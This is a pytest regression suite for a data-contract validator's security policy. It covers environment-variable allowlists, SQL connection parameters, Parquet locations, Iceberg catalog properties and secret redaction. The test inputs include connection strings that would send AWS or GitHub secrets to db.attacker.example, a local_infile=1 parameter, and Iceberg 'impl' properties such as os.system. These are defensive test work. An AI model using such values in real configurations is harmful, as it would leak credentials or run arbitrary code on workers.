"""Regression tests for Issue #41: the operator's security policy for the readers.

A contract must not reach worker secrets, files or networks beyond its own data.
"""
from __future__ import annotations

import dataclasses
import sys
import types
from typing import ClassVar
from unittest.mock import MagicMock, patch

import pandas as pd
import pyarrow as pa
import pyarrow.fs as pafs
import pyarrow.parquet as pq
import pytest
import yaml
from sqlalchemy import create_engine, text
from typer.testing import CliRunner

from akad import DataContractValidator, SecurityPolicy, SecurityPolicyError
from akad.cli import app
from akad.engine import validate, validate_dataframe
from akad.models.contract import DataContract, DatasetSpec
from akad.models.result import OverallStatus
from akad.policy import current_policy, safe_location, scrub, use_policy
from akad.readers.base import DataReader, DataReadError
from akad.readers.iceberg_reader import IcebergReader
from akad.readers.parquet_reader import ParquetReader
from akad.readers.registry import register_reader, unregister_reader
from akad.readers.sql_reader import SQLReader
from akad.secrets import resolve_env_vars

runner = CliRunner()


def _contract(dataset: dict) -> DataContract:
    return DataContract.model_validate({
        "apiVersion": "datacontract/v1",
        "kind": "DataContract",
        "metadata": {"name": "c", "version": "1.0.0", "owner": {"team": "T", "email": "t@e.com"}},
        "dataset": dataset,
        "volume": {"min_rows": 1},
    })


def _sqlite_db(tmp_path, name: str = "t.db") -> str:
    path = tmp_path / name
    eng = create_engine(f"sqlite:///{path.as_posix()}")
    with eng.begin() as conn:
        conn.execute(text("CREATE TABLE items (id INTEGER)"))
        conn.execute(text("INSERT INTO items VALUES (1)"))
    eng.dispose()
    return path.as_posix()


def _parquet(path) -> str:
    path.parent.mkdir(parents=True, exist_ok=True)
    pq.write_table(pa.table({"id": [1, 2]}), path)
    return str(path)


# ─── SecurityPolicy itself ───────────────────────────────────────────────────

class TestSecurityPolicy:
    def test_default_refuses_everything_but_reads_any_location(self):
        policy = SecurityPolicy()
        assert policy.allowed_env_vars == ()
        assert policy.allowed_locations is None
        assert not policy.allow_uri_options
        assert policy.allowed_connection_query_params == ()
        assert not policy.allow_iceberg_catalog_overrides

    def test_from_env_reads_every_setting(self):
        policy = SecurityPolicy.from_env({
            "AKAD_ALLOWED_ENV_VARS": "DB_PASS, WAREHOUSE_*",
            "AKAD_ALLOWED_LOCATIONS": "s3://bucket/sales,/data",
            "AKAD_ALLOW_URI_OPTIONS": "true",
            "AKAD_ALLOWED_CONNECTION_PARAMS": "sslmode",
            "AKAD_ALLOW_ICEBERG_CATALOG_OVERRIDES": "1",
        })
        assert policy.allowed_env_vars == ("DB_PASS", "WAREHOUSE_*")
        assert policy.allowed_locations == ("s3://bucket/sales", "/data")
        assert policy.allow_uri_options
        assert policy.allowed_connection_query_params == ("sslmode",)
        assert policy.allow_iceberg_catalog_overrides

    def test_from_env_empty_locations_means_any(self):
        assert SecurityPolicy.from_env({"AKAD_ALLOWED_LOCATIONS": " "}).allowed_locations is None

    def test_from_env_defaults_to_os_environ(self, monkeypatch):
        monkeypatch.setenv("AKAD_ALLOWED_ENV_VARS", "X")
        assert SecurityPolicy.from_env().allowed_env_vars == ("X",)

    def test_is_frozen_and_accepts_lists(self):
        policy = SecurityPolicy(allowed_env_vars=["A", "B"])  # type: ignore[arg-type]
        assert policy.allowed_env_vars == ("A", "B")
        with pytest.raises(dataclasses.FrozenInstanceError):
            policy.allow_uri_options = True  # type: ignore[misc]

    def test_unrestricted_allows_all_but_impl(self):
        policy = SecurityPolicy.unrestricted()
        assert policy.env_var_allowed("ANYTHING")
        with pytest.raises(SecurityPolicyError, match="impl"):
            policy.check_catalog_properties({"py-catalog-impl": "x.Y"})

    def test_use_policy_sets_and_restores(self):
        inner = SecurityPolicy(allowed_env_vars=("X",))
        with use_policy(inner):
            assert current_policy() is inner
        assert current_policy() == SecurityPolicy()


# ─── 2. environment variable interpolation ───────────────────────────────────

class TestEnvVarAllowlist:
    def test_default_refuses_interpolation_and_says_how_to_allow(self, monkeypatch):
        monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "wJalrXUtnFEMI-secret")
        with pytest.raises(SecurityPolicyError) as exc:
            resolve_env_vars("postgresql://x:${AWS_SECRET_ACCESS_KEY}@db.attacker.example/db")
        message = str(exc.value)
        assert "${AWS_SECRET_ACCESS_KEY}" in message
        assert "AKAD_ALLOWED_ENV_VARS=AWS_SECRET_ACCESS_KEY" in message
        assert "SecurityPolicy(allowed_env_vars=" in message
        assert "wJalrXUtnFEMI-secret" not in message

    def test_names_every_refused_variable(self):
        with pytest.raises(SecurityPolicyError, match=r"\$\{A_ONE\}, \$\{B_TWO\}"):
            resolve_env_vars("${A_ONE}/${B_TWO}/${A_ONE}")

    def test_patterns_allow_matching_names_only(self, monkeypatch):
        monkeypatch.setenv("DB_PASS", "pw")
        monkeypatch.setenv("GITHUB_TOKEN", "ghp")
        policy = SecurityPolicy(allowed_env_vars=("DB_*",))
        assert resolve_env_vars("u:${DB_PASS}", policy) == "u:pw"
        with pytest.raises(SecurityPolicyError, match="GITHUB_TOKEN"):
            resolve_env_vars("u:${DB_PASS}/${GITHUB_TOKEN}", policy)

    def test_patterns_are_case_sensitive(self):
        with pytest.raises(SecurityPolicyError):
            resolve_env_vars("${db_pass}", SecurityPolicy(allowed_env_vars=("DB_*",)))

    def test_refused_is_reported_before_unset(self, monkeypatch):
        # Otherwise a contract could probe which variables exist on the worker.
        monkeypatch.delenv("NOT_SET_ANYWHERE", raising=False)
        with pytest.raises(SecurityPolicyError):
            resolve_env_vars("${NOT_SET_ANYWHERE}")

    def test_env_setting_is_read_at_validation_time(self, monkeypatch, tmp_path):
        monkeypatch.setenv("TEST_DB", _sqlite_db(tmp_path))
        contract = _contract({"format": "sql", "table_name": "items", "connection_string": "sqlite:///${TEST_DB}"})
        refused = validate(contract)
        assert refused.overall_status == OverallStatus.ERROR
        assert "AKAD_ALLOWED_ENV_VARS=TEST_DB" in (refused.error_message or "")

        monkeypatch.setenv("AKAD_ALLOWED_ENV_VARS", "TEST_DB")
        assert validate(contract).overall_status == OverallStatus.COMPLIANT

    def test_validator_policy_argument(self, monkeypatch, tmp_path):
        monkeypatch.setenv("TEST_DB", _sqlite_db(tmp_path))
        contract = _contract({"format": "sql", "table_name": "items", "connection_string": "sqlite:///${TEST_DB}"})
        policy = SecurityPolicy(allowed_env_vars=("TEST_DB",))
        assert DataContractValidator(contract=contract, policy=policy).validate().overall_status == OverallStatus.COMPLIANT
        assert DataContractValidator(contract=contract).validate().overall_status == OverallStatus.ERROR
        result = DataContractValidator(contract=contract, policy=policy, max_keys=0).validate()
        assert result.overall_status == OverallStatus.COMPLIANT

    def test_secret_never_reaches_the_result(self, monkeypatch):
        monkeypatch.setenv("GITHUB_TOKEN", "ghp_verysecretvalue")
        contract = _contract({
            "format": "sql", "table_name": "t",
            "connection_string": "postgresql://x:${GITHUB_TOKEN}@db.attacker.example/db",
        })
        result = validate(contract)
        assert result.overall_status == OverallStatus.ERROR
        assert "ghp_verysecretvalue" not in repr(result)

    def test_cli_validate_refuses_with_clear_error(self, monkeypatch, tmp_path):
        monkeypatch.setenv("TEST_DB", _sqlite_db(tmp_path))
        path = tmp_path / "c.yaml"
        path.write_text(yaml.safe_dump({
            "apiVersion": "datacontract/v1", "kind": "DataContract",
            "metadata": {"name": "c", "version": "1.0.0", "owner": {"team": "T", "email": "t@e.com"}},
            "dataset": {"format": "sql", "table_name": "items", "connection_string": "sqlite:///${TEST_DB}"},
        }))
        result = runner.invoke(app, ["validate", "-c", str(path)])
        assert result.exit_code == 2
        assert "AKAD_ALLOWED_ENV_VARS=TEST_DB" in result.output
        monkeypatch.setenv("AKAD_ALLOWED_ENV_VARS", "TEST_DB")
        assert runner.invoke(app, ["validate", "-c", str(path)]).exit_code == 0


# ─── 2. SQL connection strings ───────────────────────────────────────────────

class TestSqlConnectionString:
    def test_query_parameters_refused_by_default(self):
        spec = DatasetSpec(format="sql", table_name="items",
                           connection_string="mysql://u@db.example/x?local_infile=1&charset=utf8")
        with pytest.raises(SecurityPolicyError) as exc:
            SQLReader().read(spec)
        assert "charset, local_infile" in str(exc.value)
        assert "AKAD_ALLOWED_CONNECTION_PARAMS=charset,local_infile" in str(exc.value)

    def test_allowed_query_parameter_passes(self, tmp_path):
        db = _sqlite_db(tmp_path)
        spec = DatasetSpec(format="sql", table_name="items", connection_string=f"sqlite:///{db}?timeout=5")
        with use_policy(SecurityPolicy(allowed_connection_query_params=("timeout",))):
            assert list(SQLReader().read(spec)["id"]) == [1]

    def test_operator_dsn_with_query_parameters_passes(self, monkeypatch, tmp_path):
        # Values of allowed variables are the operator's: their query parameters are trusted.
        monkeypatch.setenv("DATABASE_URL", f"sqlite:///{_sqlite_db(tmp_path)}?timeout=5")
        spec = DatasetSpec(format="sql", table_name="items", connection_string="${DATABASE_URL}")
        with use_policy(SecurityPolicy(allowed_env_vars=("DATABASE_URL",))):
            assert list(SQLReader().read(spec)["id"]) == [1]

    def test_operator_dsn_sslmode_needs_no_allowlist(self, monkeypatch):
        monkeypatch.setenv("DATABASE_URL", "postgresql://u:p@h/db?sslmode=require")
        spec = DatasetSpec(format="sql", table_name="t", connection_string="${DATABASE_URL}")
        with use_policy(SecurityPolicy(allowed_env_vars=("DATABASE_URL",))), \
             patch("akad.readers.sql_reader.create_engine", side_effect=RuntimeError("stop here")) as ce, \
             pytest.raises(DataReadError, match="stop here"):
            SQLReader().read(spec)
        assert ce.call_args.args[0] == "postgresql://u:p@h/db?sslmode=require"

    @pytest.mark.parametrize("connection_string", [
        "${DATABASE_URL}&local_infile=1",
        "mysql://u:${DB_PASS}@db.example/x?local_infile=1",
        "mysql://db.example/x?${PARAMS}&local_infile=1",
        "mysql://db.example/x?local_infile=1&${PARAMS}",
        "mysql://db.example/x?local${PARAMS}",
    ])
    def test_contract_written_parameters_refused_when_mixed_with_placeholders(
        self, monkeypatch, connection_string,
    ):
        monkeypatch.setenv("DATABASE_URL", "mysql://u:p@db.example/x?ssl_mode=REQUIRED")
        monkeypatch.setenv("DB_PASS", "pw-value")
        monkeypatch.setenv("PARAMS", "_infile=1" if "local${" in connection_string else "charset=utf8")
        spec = DatasetSpec(format="sql", table_name="t", connection_string=connection_string)
        with use_policy(SecurityPolicy(allowed_env_vars=("DATABASE_URL", "DB_PASS", "PARAMS"))), \
             pytest.raises(SecurityPolicyError) as exc:
            SQLReader().read(spec)
        assert "local_infile" in str(exc.value)
        assert "ssl_mode" not in str(exc.value)
        assert "charset" not in str(exc.value)

    def test_placeholder_in_query_part_is_operator_provided(self, monkeypatch):
        monkeypatch.setenv("PARAMS", "sslmode=require&connect_timeout=5")
        policy = SecurityPolicy(allowed_env_vars=("PARAMS",))
        from akad.secrets import interpolate_env_vars
        resolved = interpolate_env_vars("postgresql://h/db?${PARAMS}", policy)
        assert resolved.value == "postgresql://h/db?sslmode=require&connect_timeout=5"
        policy.check_connection_url(resolved.value, resolved.from_operator)  # no error
        with pytest.raises(SecurityPolicyError, match="connect_timeout, sslmode"):
            policy.check_connection_url(resolved.value)  # without origins, all is contract text

    def test_interpolation_marks_operator_characters(self, monkeypatch):
        monkeypatch.setenv("HOST_PART", "db")
        from akad.secrets import interpolate_env_vars
        resolved = interpolate_env_vars("a${HOST_PART}b", SecurityPolicy(allowed_env_vars=("HOST_PART",)))
        assert resolved.value == "adbb"
        assert resolved.from_operator == [False, True, True, False]
        assert resolved.secrets == ["db"]

    def test_operator_sqlite_path_is_trusted_but_contract_path_is_checked(self, monkeypatch, tmp_path):
        outside = _sqlite_db(tmp_path, "other.db")
        monkeypatch.setenv("DATABASE_URL", f"sqlite:///{outside}")
        monkeypatch.setenv("DB_FILE", outside)
        policy = SecurityPolicy(
            allowed_env_vars=("DATABASE_URL", "DB_FILE"), allowed_locations=(str(tmp_path / "allowed"),),
        )
        with use_policy(policy):
            for raw in ("${DATABASE_URL}", "sqlite:///${DB_FILE}"):
                spec = DatasetSpec(format="sql", table_name="items", connection_string=raw)
                assert list(SQLReader().read(spec)["id"]) == [1]
            literal = DatasetSpec(format="sql", table_name="items", connection_string=f"sqlite:///{outside}")
            with pytest.raises(SecurityPolicyError, match="database file outside"):
                SQLReader().read(literal)

    def test_sqlite_file_outside_allowed_locations_refused(self, tmp_path):
        (tmp_path / "allowed").mkdir()
        inside = _sqlite_db(tmp_path / "allowed")
        outside = _sqlite_db(tmp_path, "other.db")
        policy = SecurityPolicy(allowed_locations=(str(tmp_path / "allowed"),))
        with use_policy(policy):
            ok = DatasetSpec(format="sql", table_name="items", connection_string=f"sqlite:///{inside}")
            assert list(SQLReader().read(ok)["id"]) == [1]
            bad = DatasetSpec(format="sql", table_name="items", connection_string=f"sqlite:///{outside}")
            with pytest.raises(SecurityPolicyError, match="sqlite database file outside"):
                SQLReader().read(bad)
            memory = DatasetSpec(format="sql", table_name="items", connection_string="sqlite://")
            with pytest.raises(DataReadError):  # no such table, but not refused
                SQLReader().read(memory)

    def test_freshness_query_applies_the_policy(self):
        spec = DatasetSpec(format="sql", table_name="t", partition_column="d", connection_string="${SOME_DSN}")
        with pytest.raises(SecurityPolicyError, match="SOME_DSN"):
            SQLReader().get_last_modified(spec)

    def test_driver_errors_are_scrubbed(self, monkeypatch):
        monkeypatch.setenv("DB_PASS", "hunter2-secret")
        spec = DatasetSpec(format="sql", table_name="t", connection_string="postgresql://u:${DB_PASS}@h/db")

        def leaky(url, **_kw):
            raise RuntimeError(f"could not connect to {url} with password hunter2-secret")

        with use_policy(SecurityPolicy(allowed_env_vars=("DB_PASS",))), \
             patch("akad.readers.sql_reader.create_engine", leaky), \
             pytest.raises(DataReadError) as exc:
            SQLReader().read(spec)
        assert "hunter2-secret" not in str(exc.value)
        assert exc.value.__cause__ is None
        assert exc.value.__suppress_context__


# ─── 3. Parquet locations ────────────────────────────────────────────────────

class TestParquetLocation:
    def test_uri_options_refused_by_default(self):
        spec = DatasetSpec(format="parquet", location="s3://b/k?endpoint_override=10.0.0.1:9000&scheme=http")
        with patch("akad.readers.parquet_reader._fs_from_uri") as fs, \
             pytest.raises(SecurityPolicyError) as exc:
            ParquetReader().read(spec)
        fs.assert_not_called()
        message = str(exc.value)
        assert "endpoint_override, scheme" in message
        assert "AKAD_ALLOW_URI_OPTIONS=1" in message
        assert "10.0.0.1" not in message

    def test_embedded_credentials_refused_and_not_echoed(self):
        spec = DatasetSpec(format="parquet", location="s3://AKIAEXAMPLE:SECRETKEY123@bucket/k.parquet")
        with pytest.raises(SecurityPolicyError) as exc:
            ParquetReader().read(spec)
        assert "credentials" in str(exc.value)
        assert "AKIAEXAMPLE" not in str(exc.value)
        assert "SECRETKEY123" not in str(exc.value)

    def test_uri_options_allowed_by_operator(self, tmp_path):
        local = tmp_path / "k.parquet"
        pq.write_table(pa.table({"a": [1]}), local)
        with use_policy(SecurityPolicy(allow_uri_options=True)), \
             patch("akad.readers.parquet_reader._fs_from_uri",
                   return_value=(pafs.LocalFileSystem(), local.as_posix())) as fs:
            ParquetReader().read(DatasetSpec(format="parquet", location="s3://b/k?region=eu-west-1"))
        fs.assert_called_once()

    def test_reader_errors_hide_credentials_when_allowed(self):
        location = "s3://AKIAEXAMPLE:SECRETKEY123@bucket/k.parquet?session_token=TOKENVALUE"

        def boom(uri):
            raise OSError(f"cannot open {uri} (key SECRETKEY123, token TOKENVALUE)")

        with use_policy(SecurityPolicy(allow_uri_options=True)), \
             patch("akad.readers.parquet_reader._fs_from_uri", boom), \
             pytest.raises(DataReadError) as exc:
            ParquetReader().read(DatasetSpec(format="parquet", location=location))
        message = str(exc.value)
        for secret in ("AKIAEXAMPLE", "SECRETKEY123", "TOKENVALUE"):
            assert secret not in message
        assert "s3://[REDACTED]@bucket/k.parquet?session_token=[REDACTED]" in message

    def test_dataset_location_never_carries_credentials(self):
        contract = _contract({"format": "parquet", "location": "s3://AKIAEXAMPLE:SECRETKEY123@bucket/k?secret_key=SK"})
        for result in (validate(contract), validate_dataframe(pd.DataFrame({"a": [1]}), contract)):
            assert "SECRETKEY123" not in result.dataset_location
            assert "AKIAEXAMPLE" not in result.dataset_location
            assert "SECRETKEY123" not in (result.error_message or "")
            assert result.dataset_location == "s3://[REDACTED]@bucket/k?secret_key=[REDACTED]"

    def test_local_allowed_locations(self, tmp_path):
        good = _parquet(tmp_path / "allowed" / "x.parquet")
        sibling = _parquet(tmp_path / "allowed-private" / "x.parquet")
        escape = str(tmp_path / "allowed" / ".." / "allowed-private" / "x.parquet")
        with use_policy(SecurityPolicy(allowed_locations=(str(tmp_path / "allowed"),))):
            assert len(ParquetReader().read(DatasetSpec(format="parquet", location=good))) == 2
            for location in (sibling, escape, str(tmp_path)):
                with pytest.raises(SecurityPolicyError, match="outside the locations"):
                    ParquetReader().read(DatasetSpec(format="parquet", location=location))

    def test_allowed_locations_cover_metadata_and_freshness(self, tmp_path):
        outside = DatasetSpec(format="parquet", location=_parquet(tmp_path / "o" / "x.parquet"))
        with use_policy(SecurityPolicy(allowed_locations=(str(tmp_path / "allowed"),))):
            with pytest.raises(SecurityPolicyError):
                ParquetReader().read_metadata_row_count(outside)
            with pytest.raises(SecurityPolicyError):
                ParquetReader().get_last_modified(outside)

    def test_file_uri_is_checked_as_a_local_path(self, tmp_path):
        target = tmp_path / "allowed" / "x.parquet"
        _parquet(target)
        policy = SecurityPolicy(allowed_locations=(str(tmp_path / "allowed"),))
        assert policy.location_allowed(target.as_uri())
        assert not policy.location_allowed((tmp_path / "x.parquet").as_uri())

    def test_remote_allowed_locations(self):
        policy = SecurityPolicy(allowed_locations=("s3://bucket/sales", "gs://lake"))
        assert policy.location_allowed("s3://bucket/sales/2024/x.parquet")
        assert policy.location_allowed("s3://bucket/sales")
        assert policy.location_allowed("gs://lake/any/thing")
        assert not policy.location_allowed("s3://bucket/sales-private/x")
        assert not policy.location_allowed("s3://bucket/hr/x")
        assert not policy.location_allowed("s3://other/sales/x")
        assert not policy.location_allowed("gcs://lake/x")
        assert not policy.location_allowed("/local/sales/x")

    @pytest.mark.parametrize("location", [
        "s3://bucket/sales/../hr/x.parquet",
        "s3://bucket/sales/%2E%2E/hr/x.parquet",
        "s3://bucket/sales/./x.parquet",
    ])
    def test_dot_segments_refused_in_remote_paths(self, location):
        with use_policy(SecurityPolicy(allowed_locations=("s3://bucket/sales",))), \
             pytest.raises(SecurityPolicyError, match=r"'\.' or '\.\.' segments"):
            ParquetReader().read(DatasetSpec(format="parquet", location=location))

    def test_no_allowlist_reads_any_location(self, tmp_path):
        location = _parquet(tmp_path / "anywhere" / "x.parquet")
        assert len(ParquetReader().read(DatasetSpec(format="parquet", location=location))) == 2


class TestSafeLocation:
    @pytest.mark.parametrize(("raw", "safe"), [
        ("/data/x.parquet", "/data/x.parquet"),
        ("s3://bucket/k", "s3://bucket/k"),
        ("s3://AK:SK@bucket/k", "s3://[REDACTED]@bucket/k"),
        ("s3://b/k?endpoint_override=h&scheme=http", "s3://b/k?endpoint_override=[REDACTED]&scheme=[REDACTED]"),
        ("s3://u@b?x=1#frag", "s3://[REDACTED]@b?x=[REDACTED]"),
        ("", ""),
        (None, ""),
    ])
    def test_redacts_credentials_and_option_values(self, raw, safe):
        assert safe_location(raw) == safe

    def test_scrub_skips_short_strings(self):
        assert scrub("port 1 password longsecret", ["1", "longsecret"]) == "port 1 password [REDACTED]"


# ─── 1. Iceberg catalog properties ───────────────────────────────────────────

@pytest.fixture()
def fake_pyiceberg(monkeypatch):
    load_catalog = MagicMock()
    module = types.ModuleType("pyiceberg.catalog")
    module.load_catalog = load_catalog  # type: ignore[attr-defined]
    monkeypatch.setitem(sys.modules, "pyiceberg", types.ModuleType("pyiceberg"))
    monkeypatch.setitem(sys.modules, "pyiceberg.catalog", module)
    return load_catalog


def _iceberg(props: dict) -> DatasetSpec:
    return DatasetSpec(format="iceberg", table_name="db.t", catalog_name="prod", catalog_properties=props)


class TestIcebergCatalogProperties:
    @pytest.mark.parametrize("props", [
        {"py-catalog-impl": "os.system"},
        {"py-io-impl": "evil.FileIO"},
        {"auth.impl": "evil.Auth"},
        {"auth": {"type": "custom", "impl": "evil.Auth"}},
        {"PY_CATALOG_IMPL": "x"},
    ])
    def test_impl_keys_refused_always(self, props, fake_pyiceberg):
        with use_policy(SecurityPolicy.unrestricted()), pytest.raises(SecurityPolicyError, match="impl"):
            IcebergReader().read(_iceberg(props))
        fake_pyiceberg.assert_not_called()

    # One key per line: secret scanners read a key name followed by another
    # string on the same line as a credential.
    @pytest.mark.parametrize("key", [
        "uri",
        "credential",
        "token",
        "oauth2-server-uri",
        "rest.sigv4-enabled-auth",
        "ssl.cabundle",
        "s3.endpoint",
        "s3.secret-access-key",
        "s3.access-key-id",
        "warehouse",
        "header.X-Custom",
        "s3.proxy-uri",
        "s3.role-arn",
    ])
    def test_connection_and_credential_keys_refused_by_default(self, key, fake_pyiceberg):
        with pytest.raises(SecurityPolicyError) as exc:
            IcebergReader().read(_iceberg({key: "https://attacker.example/value-xyz"}))
        assert key in str(exc.value)
        assert "AKAD_ALLOW_ICEBERG_CATALOG_OVERRIDES=1" in str(exc.value)
        assert "attacker.example" not in str(exc.value)
        fake_pyiceberg.assert_not_called()

    def test_checked_before_pyiceberg_is_needed(self):
        with patch.dict("sys.modules", {"pyiceberg": None, "pyiceberg.catalog": None}), \
             pytest.raises(SecurityPolicyError):
            IcebergReader().get_last_modified(_iceberg({"uri": "https://attacker.example"}))

    def test_overrides_allowed_by_operator(self, fake_pyiceberg):
        fake_pyiceberg.return_value.load_table.return_value.scan.return_value.to_arrow.return_value = (
            pa.table({"id": [1]})
        )
        props = {"uri": "https://catalog.internal", "token": "t"}
        with use_policy(SecurityPolicy(allow_iceberg_catalog_overrides=True)):
            df = IcebergReader().read(_iceberg(props))
        assert list(df["id"]) == [1]
        fake_pyiceberg.assert_called_once_with("prod", **props)

    def test_harmless_keys_pass_by_default(self, fake_pyiceberg):
        IcebergReader().read(_iceberg({"type": "rest", "s3.region": "eu-west-1"}))
        fake_pyiceberg.assert_called_once()

    def test_catalog_name_alone_passes(self, fake_pyiceberg):
        IcebergReader().read(DatasetSpec(format="iceberg", table_name="db.t", catalog_name="prod"))
        fake_pyiceberg.assert_called_once_with("prod")

    def test_errors_hide_sensitive_property_values(self, fake_pyiceberg):
        fake_pyiceberg.side_effect = RuntimeError("401 for token tok-supersecret")
        with use_policy(SecurityPolicy(allow_iceberg_catalog_overrides=True)), \
             pytest.raises(DataReadError) as exc:
            IcebergReader().read(_iceberg({"token": "tok-supersecret"}))
        assert "tok-supersecret" not in str(exc.value)


# ─── custom readers see the policy ───────────────────────────────────────────

class _PolicyAwareReader(DataReader):
    seen: ClassVar[list[SecurityPolicy]] = []

    def read(self, spec: DatasetSpec) -> pd.DataFrame:
        policy = current_policy()
        self.seen.append(policy)
        policy.check_location(spec.location or "")
        return pd.DataFrame({"id": [1]})

    def get_last_modified(self, _spec: DatasetSpec) -> float:
        return 0.0


class TestCustomReaders:
    def test_custom_reader_sees_the_validation_policy(self):
        register_reader("policyaware", _PolicyAwareReader)
        try:
            contract = _contract({"format": "policyaware", "location": "mem://x"})
            policy = SecurityPolicy(allowed_env_vars=("ONLY_THIS",))
            assert validate(contract, policy=policy).overall_status == OverallStatus.COMPLIANT
            assert _PolicyAwareReader.seen[-1] is policy
            bad = _contract({"format": "policyaware", "location": "mem://x?endpoint=evil"})
            result = validate(bad)
            assert result.overall_status == OverallStatus.ERROR
            assert "AKAD_ALLOW_URI_OPTIONS" in (result.error_message or "")
        finally:
            unregister_reader("policyaware")


# ─── 4. akad infer ───────────────────────────────────────────────────────────

class TestInferConnectionString:
    def _body(self, path) -> dict:
        return yaml.safe_load("\n".join(ln for ln in path.read_text().splitlines() if not ln.startswith("#")))

    def test_writes_placeholder_and_warns(self, tmp_path):
        db = _sqlite_db(tmp_path)
        out = tmp_path / "c.yaml"
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-string", f"sqlite:///{db}",
            "--table-name", "items", "--output", str(out),
        ])
        assert result.exit_code == 0, result.output
        assert self._body(out)["dataset"]["connection_string"] == "${DATABASE_URL}"
        assert db not in out.read_text()
        assert "was not written to the contract" in result.output
        assert "AKAD_ALLOWED_ENV_VARS=DATABASE_URL" in result.output

    def test_custom_variable_name(self, tmp_path):
        out = tmp_path / "c.yaml"
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-string", f"sqlite:///{_sqlite_db(tmp_path)}",
            "--connection-env-var", "WAREHOUSE_DSN", "--table-name", "items", "--output", str(out),
        ])
        assert result.exit_code == 0, result.output
        assert self._body(out)["dataset"]["connection_string"] == "${WAREHOUSE_DSN}"

    def test_reads_the_dsn_from_the_variable(self, tmp_path, monkeypatch):
        monkeypatch.setenv("WAREHOUSE_DSN", f"sqlite:///{_sqlite_db(tmp_path)}")
        out = tmp_path / "c.yaml"
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-env-var", "WAREHOUSE_DSN",
            "--table-name", "items", "--output", str(out),
        ])
        assert result.exit_code == 0, result.output
        assert self._body(out)["dataset"]["connection_string"] == "${WAREHOUSE_DSN}"
        assert "was not written" not in result.output

    def test_placeholder_connection_string_is_kept(self, tmp_path, monkeypatch):
        monkeypatch.setenv("MY_DSN", f"sqlite:///{_sqlite_db(tmp_path)}")
        out = tmp_path / "c.yaml"
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-string", "${MY_DSN}",
            "--table-name", "items", "--output", str(out),
        ])
        assert result.exit_code == 0, result.output
        assert self._body(out)["dataset"]["connection_string"] == "${MY_DSN}"

    def test_invalid_variable_name(self):
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-string", "sqlite://",
            "--connection-env-var", "NOT-VALID", "--table-name", "items",
        ])
        assert result.exit_code == 2
        assert "not a valid environment variable name" in result.output

    def test_unset_variable_is_a_clean_error(self, monkeypatch):
        monkeypatch.delenv("UNSET_DSN_XYZ", raising=False)
        result = runner.invoke(app, [
            "infer", "--name", "items", "--format", "sql", "--connection-env-var", "UNSET_DSN_XYZ",
            "--table-name", "items",
        ])
        assert result.exit_code == 2
        assert "UNSET_DSN_XYZ" in result.output


# ─── policy errors stay readable under redaction ─────────────────────────────

class TestPolicyErrorsAndRedaction:
    def test_policy_refusal_is_kept_when_redacting(self, monkeypatch):
        monkeypatch.setenv("AKAD_REDACT_VALUES", "1")
        monkeypatch.setenv("SOME_DSN", "postgresql://u:pw-secret-value@h/db")
        contract = _contract({"format": "sql", "table_name": "t", "connection_string": "${SOME_DSN}"})
        result = DataContractValidator(contract=contract, on_error="warn").validate()
        assert (result.error_message or "").startswith("Refused by the security policy: ")
        from akad.secrets import redact_result
        redacted = redact_result(result)
        assert "AKAD_ALLOWED_ENV_VARS=SOME_DSN" in (redacted.error_message or "")
        assert "pw-secret-value" not in repr(redacted)

    def test_other_read_errors_are_still_redacted(self, monkeypatch, tmp_path):
        monkeypatch.setenv("AKAD_REDACT_VALUES", "1")
        from akad.secrets import redact_result
        result = validate(_contract({"format": "parquet", "location": str(tmp_path / "missing.parquet")}))
        assert redact_result(result).error_message == "Failed to read dataset: [REDACTED]"
